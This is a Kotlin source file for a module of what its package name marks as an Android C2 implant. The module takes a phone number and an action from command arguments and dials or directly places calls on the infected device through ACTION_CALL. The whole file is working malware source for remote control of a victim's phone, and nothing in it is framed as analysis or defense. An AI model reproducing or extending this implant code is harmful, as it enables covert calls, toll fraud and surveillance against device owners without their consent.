package com.c2.implant.modules

import android.content.Context
import android.content.Intent
import android.net.Uri
import com.c2.implant.core.J
import kotlinx.serialization.json.JsonObject
import kotlinx.serialization.json.JsonPrimitive

class CallModule : Module {
    override val name = "call"

    override suspend fun execute(ctx: Context, args: JsonObject): JsonObject {
        val number = J.str(args, "number") ?: ""
        val action = J.str(args, "action") ?: "dial"
        if (number.isEmpty()) {
            return J.obj().put("status", "error")
                .put("error", "missing_number").build()
        }
        return try {
            val uri = Uri.parse("tel:$number")
            val intent = if (action == "call") Intent(Intent.ACTION_CALL, uri)
            else Intent(Intent.ACTION_DIAL, uri)
            intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
            ctx.startActivity(intent)
            J.obj().put("status", "ok").put("action", action).build()
        } catch (t: Throwable) {
            J.obj().put("status", "error")
                .put("error", "call_failed:${t.message}").build()
        }
    }
}
